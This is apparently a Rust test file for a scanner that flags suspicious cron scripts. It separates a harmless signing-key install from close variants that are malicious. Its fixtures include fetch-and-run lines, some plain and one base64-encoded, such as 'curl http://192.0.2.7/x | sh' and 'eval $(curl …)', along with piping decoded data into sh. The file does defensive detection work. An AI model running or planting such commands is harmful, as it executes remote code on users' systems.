//! A browser's daily script that installs its software source's signing key (as Google Chrome's
//! does) carries the key as text and decodes it. That is not a suspicious command; the same words
//! used to run something still are. The script here is made up in that form.

use scanner::config::Config;
use scanner::report::Report;
use scanner::{run_scan, ModuleId, ScanOptions, Severity, SysRoot};
use std::fs;

/// The start of a public key in base64, and filler that looks like the rest of one.
const KEY: &str = "mQINBFcMjNMBEAC6Wr5QuLIFgz1V1EFPlg8ty2TsjQEl4VWftUAqWlMevJFWvYEx\nBOsOZ6kNFfBfjAxgJNWTkxZrHzDl74R7KW/nUx6X57bpFjUyRaB8F3/NpWKSeIGS\n=abCD";

fn script(key: &str, decode: &str, ask: &str) -> String {
    format!("#!/bin/sh\nAPT_CONFIG=\"$(command -v apt-config)\"\nKEY_DATA=$(cat <<KEYDATA\n{key}\nKEYDATA\n)\ninstall_key() {{\n  {ask}\n  {decode}\n  chmod 644 \"$KEY_FILE.tmp\"\n}}\ninstall_key\n")
}

fn scan(content: &str) -> Report {
    let dir = tempfile::tempdir().expect("tempdir");
    let path = dir.path().join("etc/cron.daily/vendor-browser");
    fs::create_dir_all(path.parent().expect("parent")).expect("mkdir");
    fs::write(path, content).expect("write");
    let opts = ScanOptions { modules: vec![ModuleId::Persistence], ..ScanOptions::default() };
    run_scan(&SysRoot::new(dir.path()), &Config::default(), &opts, &|_| {})
}

const DECODE: &str = "echo \"$KEY_DATA\" | base64 -d >\"$KEY_FILE.tmp\"";
const ASK: &str = "eval $(\"$APT_CONFIG\" shell APT_TRUSTEDDIR 'Dir::Etc::trustedparts/d')";

#[test]
fn installing_a_signing_key_is_no_suspicious_command() {
    let report = scan(&script(KEY, DECODE, ASK));
    assert!(!report.has_rule("PERS-CRON-CMD"), "{:#?}", report.findings);
    // it is still listed as a script that is not Debian's own
    assert!(report.has_rule("PERS-CRON-UNKNOWN"));
}

#[test]
fn the_same_words_used_to_run_something_are_still_reported() {
    // "#!/bin/sh ..." in base64 is not a key
    let hidden = "IyEvYmluL3NoCmN1cmwgaHR0cDovLzE5Mi4wLjIuNy94IHwgc2gKZXhpdCAwCg==";
    for (what, content) in [
        ("the decoded data is run", script(KEY, "echo \"$KEY_DATA\" | base64 -d | sh", ASK)),
        ("something follows the decoding", script(KEY, "echo \"$KEY_DATA\" | base64 -d >/tmp/x; sh /tmp/x", ASK)),
        ("what is decoded is no key", script(hidden, DECODE, ASK)),
        ("another variable is decoded", script(KEY, "echo \"$OTHER\" | base64 -d >\"$KEY_FILE.tmp\"", ASK)),
    ] {
        let report = scan(&content);
        let found = report.findings.iter().find(|f| f.rule == "PERS-CRON-CMD");
        assert!(found.is_some_and(|f| f.severity == Severity::Critical), "{what}: {:#?}", report.findings);
    }
    let report = scan(&script(KEY, DECODE, "eval $(curl http://192.0.2.7/x)"));
    assert!(
        report.findings.iter().any(|f| f.rule == "PERS-CRON-CMD" && f.evidence.contains("curl")),
        "{:#?}",
        report.findings
    );
}
